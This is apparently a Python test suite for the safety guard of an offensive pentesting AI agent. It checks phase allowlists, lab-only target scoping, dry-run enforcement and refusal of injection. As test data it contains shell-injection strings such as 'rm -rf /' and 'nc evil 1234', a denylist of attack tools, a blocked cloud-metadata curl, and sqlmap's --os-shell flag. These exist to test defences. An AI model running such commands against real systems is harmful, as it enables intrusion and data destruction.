"""A coleira do agente ofensivo. Cada teste é um mutante: se a trava sumir, reprova.

Isto existe ANTES do agente de propósito — agente ofensivo sem trava testada é o que
quebra o cliente. `LAB_ONLY=true` é lei enquanto estes testes não fecharem.
"""

from __future__ import annotations

import pytest

from orchestrator.ai.agentic.executor import (
    Phase,
    check_command,
    parse_command,
    run_in_kali,
)
from orchestrator.config import settings


@pytest.fixture(autouse=True)
def _execucao_real_ligada(monkeypatch: pytest.MonkeyPatch) -> None:
    """Estes testes exercitam o caminho que executa; o padrão é desligado."""
    from orchestrator.config import settings

    monkeypatch.setattr(settings, "AGENT_LIVE_EXECUTION", True)


@pytest.fixture(autouse=True)
def _lab(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(settings, "LAB_ONLY", True)
    monkeypatch.setattr(settings, "TARGET_ALLOWLIST", "juice-shop,dvwa")


# ---------- fase: o que não é da fase não roda ----------
def test_recon_allows_nmap() -> None:
    assert check_command(
        ["nmap", "-sV", "juice-shop"], phase=Phase.RECON, target="juice-shop"
    ).allowed


def test_recon_refuses_sqlmap() -> None:
    d = check_command(
        ["sqlmap", "-u", "http://juice-shop/x"], phase=Phase.RECON, target="juice-shop"
    )
    assert not d.allowed and "allowlist da fase" in d.reason


def test_exploit_allows_sqlmap() -> None:
    assert check_command(
        ["sqlmap", "-u", "http://juice-shop/x"], phase=Phase.EXPLOIT, target="juice-shop"
    ).allowed


# ---------- proibidos em qualquer fase ----------
@pytest.mark.parametrize("binary", ["hydra", "msfconsole", "ffuf", "hping3", "rm", "bash", "nc"])
def test_never_allowed_binaries(binary: str) -> None:
    for phase in (Phase.RECON, Phase.EXPLOIT):
        d = check_command([binary, "juice-shop"], phase=phase, target="juice-shop")
        assert not d.allowed, f"{binary} passou em {phase}"
        assert "proibido" in d.reason


# ---------- escopo: sair do alvo autorizado é bloqueado ----------
def test_refuses_target_outside_allowlist() -> None:
    d = check_command(["nmap", "10.0.0.5"], phase=Phase.RECON, target="10.0.0.5", asset_type="host")
    assert not d.allowed and "fora do escopo" in d.reason


def test_refuses_imds_target() -> None:
    d = check_command(
        ["curl", "http://169.254.169.254/"],
        phase=Phase.RECON,
        target="http://169.254.169.254/",
        asset_type="url",
    )
    assert not d.allowed and "fora do escopo" in d.reason


def test_allows_lab_target_in_allowlist() -> None:
    assert check_command(
        ["nmap", "juice-shop"], phase=Phase.RECON, target="juice-shop", asset_type="host"
    ).allowed


# ---------- injeção e flags perigosas ----------
@pytest.mark.parametrize(
    "arg", ["juice-shop; rm -rf /", "a|nc evil 1234", "$(whoami)", "`id`", "x>/tmp/y"]
)
def test_refuses_shell_metachars(arg: str) -> None:
    d = check_command(["nmap", arg], phase=Phase.RECON, target="juice-shop")
    assert not d.allowed and "metacaractere" in d.reason


@pytest.mark.parametrize("flag", ["-oN", "--output=/tmp/x", "--os-shell", "-w", "--eval"])
def test_refuses_dangerous_flags(flag: str) -> None:
    d = check_command(["sqlmap", flag], phase=Phase.EXPLOIT, target="juice-shop")
    assert not d.allowed and "recusada" in d.reason


# ---------- dry_run é enforced de verdade (antes era decorativo) ----------
async def test_dry_run_does_not_execute() -> None:
    called = False

    async def spy(argv: list[str]) -> tuple[int, str, str]:
        nonlocal called
        called = True
        return 0, "", ""

    d = await run_in_kali(
        ["nmap", "-sV", "juice-shop"],
        phase=Phase.RECON,
        target="juice-shop",
        asset_type="host",
        dry_run=True,
        runner=spy,
    )
    assert d.allowed and not d.executed and not called
    assert "dry_run" in d.reason


async def test_refused_command_never_reaches_the_runner() -> None:
    called = False

    async def spy(argv: list[str]) -> tuple[int, str, str]:
        nonlocal called
        called = True
        return 0, "", ""

    d = await run_in_kali(
        ["hydra", "-l", "admin", "juice-shop"],
        phase=Phase.EXPLOIT,
        target="juice-shop",
        asset_type="host",
        dry_run=False,
        runner=spy,
    )
    assert not d.allowed and not d.executed
    assert not called, "comando proibido chegou ao executor"


async def test_allowed_command_executes_in_kali_mode() -> None:
    async def fake(argv: list[str]) -> tuple[int, str, str]:
        assert argv[:3] == ["docker", "exec", "cai-kali-toolbox"]
        return 0, "PORT 80/tcp open", ""

    d = await run_in_kali(
        ["nmap", "-sV", "juice-shop"],
        phase=Phase.RECON,
        target="juice-shop",
        asset_type="host",
        dry_run=False,
        runner=fake,
        mode="kali",
    )
    assert d.executed and d.exit_code == 0 and "80/tcp" in d.stdout


async def test_allowed_command_executes_in_local_mode() -> None:
    """O stack que o RoqueShield publica não sobe o kali-toolbox — sem o modo local o
    agente não rodaria lá. A coleira é a mesma; muda só onde o processo nasce."""

    async def fake(argv: list[str]) -> tuple[int, str, str]:
        assert argv[0] == "nmap" and "docker" not in argv
        return 0, "PORT 443/tcp open", ""

    d = await run_in_kali(
        ["nmap", "-sV", "juice-shop"],
        phase=Phase.RECON,
        target="juice-shop",
        asset_type="host",
        dry_run=False,
        runner=fake,
        mode="local",
    )
    assert d.executed and "443/tcp" in d.stdout


async def test_leash_is_identical_in_local_mode() -> None:
    """Mutante: o modo local NÃO pode ser um caminho mais frouxo que o Kali."""
    called = False

    async def spy(argv: list[str]) -> tuple[int, str, str]:
        nonlocal called
        called = True
        return 0, "", ""

    # o caminho aqui é só o argumento que a coleira precisa recusar (flag de escrita)
    out_flag = ["nmap", "-oN", "/tmp/x", "juice-shop"]  # noqa: S108
    for cmd in (["hydra", "-l", "admin", "juice-shop"], out_flag):
        d = await run_in_kali(
            cmd,
            phase=Phase.EXPLOIT,
            target="juice-shop",
            asset_type="host",
            dry_run=False,
            runner=spy,
            mode="local",
        )
        assert not d.allowed and not d.executed
    assert not called


def test_parse_command_never_uses_shell() -> None:
    assert parse_command("nmap -sV juice-shop") == ["nmap", "-sV", "juice-shop"]
    # o ';' vira argumento, não separador de comando — e o check recusa depois
    assert ";" in " ".join(parse_command("nmap 'a;b'"))


def test_coleira_recusa_comando_de_rede_contra_alvo_de_codigo_com_motivo_certo() -> None:
    """Antes o motivo era "projeto deve ter de 1 a 64 caracteres": verdade nenhuma."""
    from orchestrator.ai.agentic.executor import Phase, check_command

    d = check_command(
        ["curl", "http://lab-sast-qa"],
        phase=Phase.RECON,
        target="code://lab-sast-qa/src/app.js",
        asset_type="repo",
    )
    assert not d.allowed
    assert "não um host" in d.reason
    assert "1 a 64" not in d.reason


def test_alvo_de_rede_por_tipo_e_por_esquema() -> None:
    from orchestrator.ai.agentic.executor import alvo_de_rede

    assert alvo_de_rede("juice-shop", "host")
    assert alvo_de_rede("http://juice-shop:3000", "url")
    assert not alvo_de_rede("code://proj/a.py", None)
    assert not alvo_de_rede("https://github.com/x/y", "repo")
    assert not alvo_de_rede("nginx:1.25", "image")
